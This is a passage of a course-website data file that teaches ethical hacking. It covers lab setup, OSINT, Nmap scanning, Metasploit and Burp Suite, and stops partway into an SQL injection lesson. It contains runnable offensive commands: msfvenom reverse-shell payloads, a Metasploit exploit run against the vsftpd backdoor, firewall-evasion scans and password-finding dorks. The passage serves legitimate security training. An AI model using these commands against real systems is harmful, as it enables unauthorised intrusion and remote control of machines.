<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Add custom speed aliases to ~/.zshrc</span>
<span class="command">echo "alias listen='nc -lvnp 4444'" >> ~/.zshrc</span>
<span class="command">echo "alias pyhttp='python3 -m http.server 8000'" >> ~/.zshrc</span>
<span class="command">echo "alias fastscan='nmap -sS -T4 -p-'" >> ~/.zshrc</span>
<span class="command">source ~/.zshrc</span></pre></div></div>
`
      },
      {
        id: 'l10-4',
        title: 'Building & Connecting Vulnerable Labs',
        duration: '16 min',
        difficulty: 'Intermediate',
        content: `
<h2>Setting Up Your Practice Lab</h2>
<p>To practice ethical hacking techniques legally and safely, you need vulnerable target machines. In this lesson, we cover setting up local vulnerable labs using Docker and connecting to online practice platforms like HackTheBox and TryHackMe.</p>

<h2>Docker-Based Target Environments</h2>
<p>Docker lets you launch isolated vulnerable web applications in seconds without setting up full virtual machines.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Install Docker on Kali</span>
<span class="command">sudo apt update && sudo apt install docker.io -y</span>
<span class="command">sudo systemctl enable --now docker</span>
<span class="command">sudo usermod -aG docker $USER</span>

<span class="comment"># Launch DVWA (Damn Vulnerable Web Application)</span>
<span class="command">docker run --rm -it -p 80:80 vulnerables/web-dvwa</span>
<span class="comment"># Access in browser at http://localhost (Default login: admin / password)</span>

<span class="comment"># Launch OWASP Juice Shop</span>
<span class="command">docker run --rm -p 3000:3000 bkimminich/juice-shop</span>
<span class="comment"># Access in browser at http://localhost:3000</span>

<span class="comment"># Launch WebGoat</span>
<span class="command">docker run --rm -p 8080:8080 webgoat/webgoat</span></pre></div></div>

<h2>Connecting to TryHackMe & HackTheBox VPNs</h2>
<p>Online laboratories provide real-world targets over secure OpenVPN tunnels.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Download your OpenVPN configuration profile (.ovpn) from THM or HTB</span>
<span class="command">sudo openvpn ~/Downloads/username.ovpn</span>

<span class="comment"># Open a new terminal tab and verify the VPN tunnel interface (tun0)</span>
<span class="command">ip addr show tun0</span>
<span class="output">tun0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST> mtu 1500
    inet 10.10.14.50 netmask 255.255.254.0</span>

<span class="comment"># Ping a test machine in the VPN lab network</span>
<span class="command">ping -c 4 10.10.10.2</span></pre></div></div>

<div class="info-box tip">
  <span class="icon">💡</span>
  <div class="content">
    <div class="title">Lab Setup Best Practices</div>
    <div class="text">Always set your target VMs and Kali Linux VM to the same <strong>Host-Only</strong> or <strong>Internal Network</strong> adapter in VirtualBox/VMware when testing locally so they can communicate securely without exposing vulnerable apps to your local home WiFi.</div>
  </div>
</div>
`
      }
    ]
  },

  // ─── MODULE 11 ────────────────────────────────────────
  {
    id: 'm11',
    number: 11,
    title: 'Information Gathering & Reconnaissance',
    desc: 'Master passive and active reconnaissance techniques — the foundation of every hack.',
    icon: '🔍',
    lessons: [
      {
        id: 'l11-1',
        title: 'Passive Reconnaissance',
        duration: '14 min',
        difficulty: 'Intermediate',
        content: `
<h2>What is Passive Reconnaissance?</h2>
<p>Passive reconnaissance involves gathering information about a target <strong>without directly interacting</strong> with the target's systems. You use publicly available information, making it virtually undetectable.</p>

<h2>OSINT Tools & Techniques</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># WHOIS — Domain registration information</span>
<span class="command">whois example.com</span>
<span class="comment"># Reveals: registrant, nameservers, creation/expiry dates</span>

<span class="comment"># DNS Reconnaissance</span>
<span class="command">dig example.com ANY</span>                <span class="comment"># All DNS records</span>
<span class="command">dig example.com MX</span>                 <span class="comment"># Mail servers</span>
<span class="command">dig example.com NS</span>                 <span class="comment"># Name servers</span>
<span class="command">dig example.com TXT</span>                <span class="comment"># TXT records (SPF, DKIM)</span>

<span class="comment"># DNS Zone Transfer (if misconfigured)</span>
<span class="command">dig axfr @ns1.example.com example.com</span>

<span class="comment"># theHarvester — Email, subdomain, and name gathering</span>
<span class="command">theHarvester -d example.com -b google</span>
<span class="command">theHarvester -d example.com -b all -l 500</span>

<span class="comment"># Subdomain Enumeration</span>
<span class="command">sublist3r -d example.com</span>
<span class="command">amass enum -d example.com</span>

<span class="comment"># Google Dorking (advanced search operators)</span>
<span class="output">site:example.com filetype:pdf</span>
<span class="output">site:example.com inurl:admin</span>
<span class="output">site:example.com intitle:"index of"</span>
<span class="output">"example.com" ext:sql | ext:db | ext:log</span>
<span class="output">site:example.com intext:password</span>

<span class="comment"># Shodan — Search engine for internet-connected devices</span>
<span class="command">shodan search "apache" "country:US"</span>

<span class="comment"># Check web technologies</span>
<span class="command">whatweb example.com</span></pre></div></div>

<div class="info-box note">
  <span class="icon">📘</span>
  <div class="content">
    <div class="title">OSINT Resources</div>
    <div class="text"><strong>Shodan.io</strong> — Search engine for IoT devices and servers. <strong>Censys.io</strong> — Internet-wide scan data. <strong>crt.sh</strong> — Certificate transparency log search. <strong>Hunter.io</strong> — Find email addresses for a domain. <strong>Wayback Machine</strong> — Historical website snapshots.</div>
  </div>
</div>
`
      },
      {
        id: 'l11-2',
        title: 'Active Scanning with Nmap',
        duration: '20 min',
        difficulty: 'Intermediate',
        content: `
<h2>Nmap — The Network Mapper</h2>
<p>Nmap is the most powerful and widely-used network scanning tool in the world. It can discover hosts, enumerate open ports, detect services and OS versions, and even run vulnerability scripts. Nmap is your <strong>go-to tool</strong> for active reconnaissance.</p>

<h2>Basic Scans</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Basic scan (scans top 1000 ports)</span>
<span class="command">nmap 192.168.1.100</span>

<span class="comment"># Scan specific ports</span>
<span class="command">nmap -p 80,443,22,21 192.168.1.100</span>

<span class="comment"># Scan port range</span>
<span class="command">nmap -p 1-1000 192.168.1.100</span>

<span class="comment"># Scan ALL ports (1-65535)</span>
<span class="command">nmap -p- 192.168.1.100</span>

<span class="comment"># Scan a subnet</span>
<span class="command">nmap 192.168.1.0/24</span>

<span class="comment"># Scan from a file of targets</span>
<span class="command">nmap -iL targets.txt</span>

<span class="comment"># Ping scan only (host discovery)</span>
<span class="command">nmap -sn 192.168.1.0/24</span></pre></div></div>

<h2>Scan Types</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># TCP SYN scan (stealth, default with sudo)</span>
<span class="command">sudo nmap -sS 192.168.1.100</span>

<span class="comment"># TCP Connect scan (without root)</span>
<span class="command">nmap -sT 192.168.1.100</span>

<span class="comment"># UDP scan</span>
<span class="command">sudo nmap -sU 192.168.1.100</span>

<span class="comment"># Combined TCP + UDP scan</span>
<span class="command">sudo nmap -sS -sU 192.168.1.100</span>

<span class="comment"># Service version detection</span>
<span class="command">nmap -sV 192.168.1.100</span>

<span class="comment"># OS detection</span>
<span class="command">sudo nmap -O 192.168.1.100</span>

<span class="comment"># Aggressive scan (OS + Version + Scripts + Traceroute)</span>
<span class="command">nmap -A 192.168.1.100</span>

<span class="comment"># Vulnerability scanning with scripts</span>
<span class="command">nmap --script=vuln 192.168.1.100</span>

<span class="comment"># Run specific Nmap scripts</span>
<span class="command">nmap --script=http-enum 192.168.1.100</span>
<span class="command">nmap --script=smb-vuln* 192.168.1.100</span>
<span class="command">nmap --script=ftp-anon 192.168.1.100</span></pre></div></div>

<h2>Advanced Nmap Techniques</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Speed up scans (-T0 to -T5, default is -T3)</span>
<span class="command">nmap -T4 -p- 192.168.1.100</span>

<span class="comment"># Save output to file (all formats)</span>
<span class="command">nmap -oA scan_results 192.168.1.100</span>
<span class="comment"># Creates: scan_results.nmap, scan_results.xml, scan_results.gnmap</span>

<span class="comment"># Evade firewalls</span>
<span class="command">nmap -f 192.168.1.100</span>                <span class="comment"># Fragment packets</span>
<span class="command">nmap -D RND:5 192.168.1.100</span>         <span class="comment"># Use decoys</span>
<span class="command">nmap --source-port 53 192.168.1.100</span>  <span class="comment"># Spoof source port</span>
<span class="command">nmap -Pn 192.168.1.100</span>               <span class="comment"># Skip ping (treat host as up)</span>

<span class="comment"># 🏆 THE ULTIMATE NMAP SCAN (most comprehensive)</span>
<span class="command">sudo nmap -sS -sV -sC -O -p- -T4 -oA full_scan 192.168.1.100</span>
<span class="comment"># -sS = SYN scan</span>
<span class="comment"># -sV = Version detection</span>
<span class="comment"># -sC = Default scripts</span>
<span class="comment"># -O  = OS detection</span>
<span class="comment"># -p- = All ports</span>
<span class="comment"># -T4 = Aggressive timing</span></pre></div></div>

<h2>Nmap Scan Types Reference</h2>
<table class="command-table">
  <thead><tr><th>Flag</th><th>Scan Type</th><th>Description</th></tr></thead>
  <tbody>
    <tr><td><code>-sS</code></td><td>SYN Scan</td><td>Stealthy, half-open connection (requires root)</td></tr>
    <tr><td><code>-sT</code></td><td>TCP Connect</td><td>Full TCP connection (no root needed)</td></tr>
    <tr><td><code>-sU</code></td><td>UDP Scan</td><td>Scans UDP ports (slower)</td></tr>
    <tr><td><code>-sV</code></td><td>Version</td><td>Detect service versions</td></tr>
    <tr><td><code>-sC</code></td><td>Script</td><td>Run default NSE scripts</td></tr>
    <tr><td><code>-sn</code></td><td>Ping</td><td>Host discovery only, no port scan</td></tr>
    <tr><td><code>-sA</code></td><td>ACK Scan</td><td>Detect firewall rules</td></tr>
    <tr><td><code>-sN</code></td><td>NULL Scan</td><td>Stealthy scan with no flags set</td></tr>
    <tr><td><code>-sF</code></td><td>FIN Scan</td><td>Stealthy scan with FIN flag</td></tr>
    <tr><td><code>-sX</code></td><td>Xmas Scan</td><td>Sets FIN, PSH, URG flags</td></tr>
  </tbody>
</table>
`
      }
    ]
  },

  // ─── MODULE 12 ────────────────────────────────────────
  {
    id: 'm12',
    number: 12,
    title: 'Vulnerability Analysis & Exploitation',
    desc: 'Discover vulnerabilities and learn the Metasploit Framework for exploitation.',
    icon: '💀',
    lessons: [
      {
        id: 'l12-1',
        title: 'Vulnerability Scanning',
        duration: '14 min',
        difficulty: 'Advanced',
        content: `
<h2>Understanding Vulnerability Assessment</h2>
<p>Vulnerability scanning is the process of identifying security weaknesses in systems, applications, and networks. After reconnaissance, the next step is to analyze discovered services for known vulnerabilities.</p>

<h2>Nikto — Web Server Scanner</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Basic web server scan</span>
<span class="command">nikto -h http://192.168.1.100</span>

<span class="comment"># Scan with SSL</span>
<span class="command">nikto -h https://192.168.1.100 -ssl</span>

<span class="comment"># Scan on custom port</span>
<span class="command">nikto -h 192.168.1.100 -p 8080</span>

<span class="comment"># Save output to file</span>
<span class="command">nikto -h 192.168.1.100 -o results.html -Format htm</span></pre></div></div>

<h2>SearchSploit — Offline Exploit Database</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Search for exploits</span>
<span class="command">searchsploit apache 2.4</span>
<span class="command">searchsploit wordpress 5.0</span>
<span class="command">searchsploit vsftpd 2.3.4</span>

<span class="comment"># View exploit details</span>
<span class="command">searchsploit -x 49757</span>

<span class="comment"># Copy exploit to current directory</span>
<span class="command">searchsploit -m 49757</span>

<span class="comment"># Update the database</span>
<span class="command">searchsploit -u</span></pre></div></div>

<h2>Web Enumeration Tools</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Gobuster — Directory brute-forcing</span>
<span class="command">gobuster dir -u http://192.168.1.100 -w /usr/share/wordlists/dirb/common.txt</span>
<span class="command">gobuster dir -u http://target.com -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt</span>

<span class="comment"># Dirb — Similar to Gobuster</span>
<span class="command">dirb http://192.168.1.100</span>
<span class="command">dirb http://192.168.1.100 /usr/share/wordlists/dirb/big.txt</span>

<span class="comment"># Ffuf — Fast web fuzzer</span>
<span class="command">ffuf -u http://192.168.1.100/FUZZ -w /usr/share/wordlists/dirb/common.txt</span>

<span class="comment"># Enum4linux — SMB enumeration</span>
<span class="command">enum4linux -a 192.168.1.100</span>

<span class="comment"># SMBclient — Access SMB shares</span>
<span class="command">smbclient -L //192.168.1.100 -N</span>            <span class="comment"># List shares</span>
<span class="command">smbclient //192.168.1.100/share -N</span>          <span class="comment"># Connect to share</span></pre></div></div>
`
      },
      {
        id: 'l12-2',
        title: 'Metasploit Framework',
        duration: '22 min',
        difficulty: 'Advanced',
        content: `
<h2>Metasploit — The Exploitation Framework</h2>
<p>Metasploit is the world's most popular penetration testing framework. It provides a complete environment for developing, testing, and executing exploits against target systems.</p>

<h2>Setting Up Metasploit</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Start PostgreSQL database</span>
<span class="command">sudo systemctl start postgresql</span>

<span class="comment"># Initialize the Metasploit database</span>
<span class="command">sudo msfdb init</span>

<span class="comment"># Launch Metasploit console</span>
<span class="command">msfconsole</span>

<span class="comment"># Check database connection</span>
<span class="command">msf6 > db_status</span>
<span class="output">[*] Connected to msf. Connection type: postgresql.</span></pre></div></div>

<h2>Metasploit Workflow</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># 1. Search for exploits</span>
<span class="command">msf6 > search vsftpd</span>
<span class="command">msf6 > search type:exploit platform:linux apache</span>
<span class="command">msf6 > search cve:2021-44228</span>

<span class="comment"># 2. Select an exploit</span>
<span class="command">msf6 > use exploit/unix/ftp/vsftpd_234_backdoor</span>

<span class="comment"># 3. View exploit information</span>
<span class="command">msf6 exploit(...) > info</span>

<span class="comment"># 4. View required options</span>
<span class="command">msf6 exploit(...) > show options</span>

<span class="comment"># 5. Set target parameters</span>
<span class="command">msf6 exploit(...) > set RHOSTS 192.168.1.100</span>
<span class="command">msf6 exploit(...) > set RPORT 21</span>

<span class="comment"># 6. Select payload</span>
<span class="command">msf6 exploit(...) > show payloads</span>
<span class="command">msf6 exploit(...) > set PAYLOAD cmd/unix/interact</span>

<span class="comment"># 7. Run the exploit</span>
<span class="command">msf6 exploit(...) > exploit</span>
<span class="comment"># or</span>
<span class="command">msf6 exploit(...) > run</span></pre></div></div>

<h2>Essential Metasploit Commands</h2>
<table class="command-table">
  <thead><tr><th>Command</th><th>Description</th></tr></thead>
  <tbody>
    <tr><td><code>search</code></td><td>Search for modules by name, CVE, platform</td></tr>
    <tr><td><code>use</code></td><td>Select a module to use</td></tr>
    <tr><td><code>info</code></td><td>Display detailed info about current module</td></tr>
    <tr><td><code>show options</code></td><td>Show configurable options</td></tr>
    <tr><td><code>set / unset</code></td><td>Set or clear a module option</td></tr>
    <tr><td><code>setg</code></td><td>Set a global option (persists across modules)</td></tr>
    <tr><td><code>exploit / run</code></td><td>Execute the module</td></tr>
    <tr><td><code>back</code></td><td>Deselect the current module</td></tr>
    <tr><td><code>sessions</code></td><td>List active sessions</td></tr>
    <tr><td><code>sessions -i 1</code></td><td>Interact with session 1</td></tr>
    <tr><td><code>background</code></td><td>Background the current session</td></tr>
    <tr><td><code>db_nmap</code></td><td>Run Nmap and save results to database</td></tr>
    <tr><td><code>hosts</code></td><td>View discovered hosts</td></tr>
    <tr><td><code>services</code></td><td>View discovered services</td></tr>
    <tr><td><code>vulns</code></td><td>View discovered vulnerabilities</td></tr>
  </tbody>
</table>

<h2>MSFvenom — Payload Generation</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Generate a reverse shell payload (Linux)</span>
<span class="command">msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f elf -o shell.elf</span>

<span class="comment"># Generate a reverse shell payload (Windows)</span>
<span class="command">msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f exe -o shell.exe</span>

<span class="comment"># Generate a PHP reverse shell</span>
<span class="command">msfvenom -p php/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f raw -o shell.php</span>

<span class="comment"># Generate a Python reverse shell</span>
<span class="command">msfvenom -p python/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -o shell.py</span>

<span class="comment"># List all available payloads</span>
<span class="command">msfvenom --list payloads</span>

<span class="comment"># List available formats</span>
<span class="command">msfvenom --list formats</span>

<span class="comment"># List available encoders</span>
<span class="command">msfvenom --list encoders</span></pre></div></div>

<h2>Setting Up a Listener</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># In Metasploit — Multi/handler listener</span>
<span class="command">msf6 > use exploit/multi/handler</span>
<span class="command">msf6 exploit(handler) > set PAYLOAD windows/x64/meterpreter/reverse_tcp</span>
<span class="command">msf6 exploit(handler) > set LHOST 192.168.1.50</span>
<span class="command">msf6 exploit(handler) > set LPORT 4444</span>
<span class="command">msf6 exploit(handler) > exploit</span>
<span class="output">[*] Started reverse TCP handler on 192.168.1.50:4444</span>

<span class="comment"># Simple Netcat listener (alternative)</span>
<span class="command">nc -lvnp 4444</span></pre></div></div>

<div class="info-box danger">
  <span class="icon">🔴</span>
  <div class="content">
    <div class="title">Legal Reminder</div>
    <div class="text">Never use Metasploit or any exploitation tool against systems you don't own or don't have written authorization to test. Practice on legal targets: <strong>Metasploitable 2/3</strong>, <strong>DVWA</strong>, <strong>VulnHub VMs</strong>, <strong>HackTheBox</strong>, <strong>TryHackMe</strong>.</div>
  </div>
</div>
`
      }
    ]
  },

  // ─── MODULE 13 ────────────────────────────────────────
  {
    id: 'm13',
    number: 13,
    title: 'Web Application Hacking',
    desc: 'Master complete web security — HTTP protocol, Burp Suite, OWASP Top 10, SQLi, XSS, LFI/RFI, Web Shells, SSRF, and IDOR.',
    icon: '🕸️',
    lessons: [
      {
        id: 'l13-1',
        title: 'Web Fundamentals & HTTP Architecture',
        duration: '16 min',
        difficulty: 'Advanced',
        content: `
<h2>Web Application Security Fundamentals</h2>
<p>To hack web applications effectively, you must first understand how the modern web works. Web applications rely on the client-server model over the <strong>HTTP/HTTPS</strong> protocol. Every request and response contains structural components that can be manipulated by security testers.</p>

<h2>HTTP Methods & Verbs</h2>
<table class="command-table">
  <thead><tr><th>Method</th><th>Description</th><th>Security Considerations</th></tr></thead>
  <tbody>
    <tr><td><code>GET</code></td><td>Retrieve data from server</td><td>Parameters in URL string (logged in server logs & browser history)</td></tr>
    <tr><td><code>POST</code></td><td>Submit data to server</td><td>Parameters in request body (used for logins, form submissions)</td></tr>
    <tr><td><code>PUT</code></td><td>Replace or upload target resource</td><td>Can allow unauthorized file uploads if misconfigured</td></tr>
    <tr><td><code>DELETE</code></td><td>Remove resource from server</td><td>Destructive action — test for improper access control</td></tr>
    <tr><td><code>OPTIONS</code></td><td>Query allowed HTTP methods</td><td>Reveals enabled API methods & CORS policy rules</td></tr>
    <tr><td><code>PATCH</code></td><td>Partial modification of resource</td><td>Often vulnerable to Mass Assignment vulnerabilities</td></tr>
  </tbody>
</table>

<h2>HTTP Request & Response Structure</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">http</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Sample HTTP Request</span>
POST /api/v1/login HTTP/1.1
Host: target.com
User-Agent: Mozilla/5.0 (Kali Linux)
Content-Type: application/json
Authorization: Bearer eyJhbGciOiJIUzI1Ni...
Cookie: PHPSESSID=9a8b7c6d5e4f3a2b1c

{"username": "admin", "password": "password123"}

<span class="comment"># Sample HTTP Response</span>
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Set-Cookie: session_token=xyz789; Secure; HttpOnly; SameSite=Strict
Access-Control-Allow-Origin: https://target.com

{"status": "success", "user_id": 1}</pre></div></div>

<h2>Cookies, Sessions & JWT Tokens</h2>
<ul>
  <li><strong>Cookies</strong> — Key-value pairs stored in the browser. Must use <code>HttpOnly</code> (prevents XSS access) and <code>Secure</code> (HTTPS only) flags.</li>
  <li><strong>JWT (JSON Web Tokens)</strong> — Stateless tokens encoded in Base64 containing Header, Payload, and Signature. Commonly tested for signature bypasses (alg: "none").</li>
  <li><strong>Same-Origin Policy (SOP)</strong> — Browser security rule restricting scripts from one origin from reading data from another origin unless permitted by <strong>CORS</strong>.</li>
</ul>

<h2>OWASP Top 10 Overview</h2>
<p>The <strong>OWASP Top 10</strong> is the global standard benchmark for web application security awareness:</p>
<ul>
  <li><strong>A01: Broken Access Control</strong> — IDOR, path traversal, privilege escalation</li>
  <li><strong>A02: Cryptographic Failures</strong> — Weak hashing, sensitive data exposure</li>
  <li><strong>A03: Injection</strong> — SQLi, Command Injection, LDAP injection</li>
  <li><strong>A04: Insecure Design</strong> — Architecture level flaws</li>
  <li><strong>A05: Security Misconfiguration</strong> — Default passwords, verbose errors, open S3 buckets</li>
  <li><strong>A06: Vulnerable Components</strong> — Outdated libraries and CVEs</li>
  <li><strong>A07: Identification & Auth Failures</strong> — Weak passwords, session fixation</li>
  <li><strong>A08: Software & Data Integrity Failures</strong> — Untrusted updates, deserialization</li>
  <li><strong>A09: Security Logging Failures</strong> — Missing detection and audit logs</li>
  <li><strong>A10: Server-Side Request Forgery (SSRF)</strong> — Coercing server to send unauthorized requests</li>
</ul>
`
      },
      {
        id: 'l13-2',
        title: 'Burp Suite & OWASP ZAP Masterclass',
        duration: '20 min',
        difficulty: 'Advanced',
        content: `
<h2>Burp Suite Professional & Community Setup</h2>
<p>Burp Suite acts as an inline HTTP proxy, allowing security engineers to analyze, intercept, and modify web traffic on the fly.</p>

<h2>Setting Up Proxy & SSL CA Certificate</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># 1. Launch Burp Suite from Kali terminal</span>
<span class="command">burpsuite &</span>

<span class="comment"># 2. Configure Firefox / FoxyProxy extension to route traffic through 127.0.0.1:8080</span>

<span class="comment"># 3. Export & Install Burp CA Certificate</span>
<span class="command">curl http://127.0.0.1:8080/cert -o cacert.der</span>
<span class="comment"># Import cacert.der into Firefox Settings -> Certificates -> Authorities -> Trust for Websites</span></pre></div></div>

<h2>Burp Core Modules</h2>
<table class="command-table">
  <thead><tr><th>Module</th><th>Shortcut</th><th>Primary Function</th></tr></thead>
  <tbody>
    <tr><td><strong>Proxy</strong></td><td><code>Ctrl + Shift + P</code></td><td>Intercept and edit live HTTP/HTTPS requests/responses</td></tr>
    <tr><td><strong>Repeater</strong></td><td><code>Ctrl + R</code></td><td>Replay modified requests iteratively for manual bug testing</td></tr>
    <tr><td><strong>Intruder</strong></td><td><code>Ctrl + I</code></td><td>Automate payload injection for brute forcing & fuzzing</td></tr>
    <tr><td><strong>Match & Replace</strong></td><td>Proxy Options</td><td>Automatically rewrite request headers (e.g. inject X-Forwarded-For)</td></tr>
    <tr><td><strong>Decoder</strong></td><td>Tab</td><td>Decode/encode Base64, URL, Hex, HTML, and compute MD5/SHA256 hashes</td></tr>
    <tr><td><strong>Comparer</strong></td><td>Tab</td><td>Perform visual diff between two response pages to catch subtle changes</td></tr>
  </tbody>
</table>

<h2>Intruder Attack Modes</h2>
<ul>
  <li><strong>Sniper</strong> — Uses a single payload set. Replaces each payload position one by one.</li>
  <li><strong>Battering Ram</strong> — Uses a single payload set. Replaces all payload positions simultaneously with the same payload.</li>
  <li><strong>Pitchfork</strong> — Uses multiple payload sets. Iterates through set 1 and set 2 in parallel.</li>
  <li><strong>Cluster Bomb</strong> — Uses multiple payload sets. Tries every permutation of payload combinations (ideal for username + password brute force).</li>
</ul>

<h2>OWASP ZAP (Zed Attack Proxy)</h2>
<p>OWASP ZAP is an open-source alternative to Burp Suite with automated scanning capabilities.</p>

<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Launch OWASP ZAP CLI automated spider & active scan</span>
<span class="command">zaproxy -cmd -quickurl http://192.168.1.100 -quickout report.html</span></pre></div></div>
`
      },
      {
        id: 'l13-3',
        title: 'Web Reconnaissance & Content Discovery',
        duration: '18 min',
        difficulty: 'Advanced',
        content: `
<h2>Web Content & Endpoint Discovery</h2>
<p>Web reconnaissance involves uncovering hidden directories, administration portals, backup files (<code>.bak</code>, <code>.old</code>, <code>.zip</code>), configuration files, and API endpoints that developers didn't intend to expose publicly.</p>

<h2>Directory & File Fuzzing Tools</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Feroxbuster — Ultra-fast recursive directory discovery in Rust</span>
<span class="command">feroxbuster -u http://192.168.1.100 -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,html,js,txt,json</span>

<span class="comment"># Gobuster — Multithreaded Go directory & DNS brute-forcer</span>
<span class="command">gobuster dir -u http://192.168.1.100 -w /usr/share/wordlists/dirb/common.txt -x .php,.txt,.bak</span>

<span class="comment"># Ffuf — Flexible web fuzzer</span>
<span class="command">ffuf -u http://192.168.1.100/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200,301,302</span>

<span class="comment"># Fuzzing GET Parameters with ffuf</span>
<span class="command">ffuf -u http://192.168.1.100/page.php?FUZZ=test -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fs 4242</span></pre></div></div>

<h2>Extracting API Endpoints from JavaScript</h2>
<div class="code-block"><div class="code-header"><div class="code-dots"><span class="code-dot red"></span><span class="code-dot yellow"></span><span class="code-dot green"></span></div><span class="code-lang">bash</span><button class="code-copy" onclick="copyCode(this)">📋 Copy</button></div><div class="code-body"><pre><span class="comment"># Extract endpoints from JS files using katana & linkfinder</span>
<span class="command">katana -u http://target.com -jc | grep "\.js$" | xargs -I % curl -s % | grep -oE "https?://[a-zA-Z0-9./?=_-]+"</span>

<span class="comment"># Fetch historical endpoints from Wayback Machine</span>
<span class="command">waybackurls target.com | grep -E "\.(php|json|asp|aspx)"</span></pre></div></div>
`
      },
      {
        id: 'l13-4',
        title: 'SQL Injection (SQLi) In-Depth Masterclass',
        duration: '25 min',
        difficulty: 'Advanced',
        content: `
<h2>Understanding SQL Injection</h2>
<p>SQL Injection occurs when untrusted user input is directly concatenated into SQL database queries. This allows an attacker to alter query logic, extract data, bypass authentication, write web shells, or execute system commands.</p>

<h2>SQLi Types & Vectors</h2>
<table class="command-table">
  <thead><tr><th>SQLi Type</th><th>Mechanism</th><th>Detection Signal</th></tr></thead>
  <tbody>
    <tr><td><strong>In-Band (UNION-based)</strong></td><td>Combines results from original query with attacker query using <code>UNION SELECT</code></td><td>Direct display of database data on web page</td></tr>
    <tr><td><strong>Error-Based</strong></td><td>Triggers database syntax error containing data inside error message</td><td>Database error returned (e.g. <code>syntax error near...</code>)</td></tr>
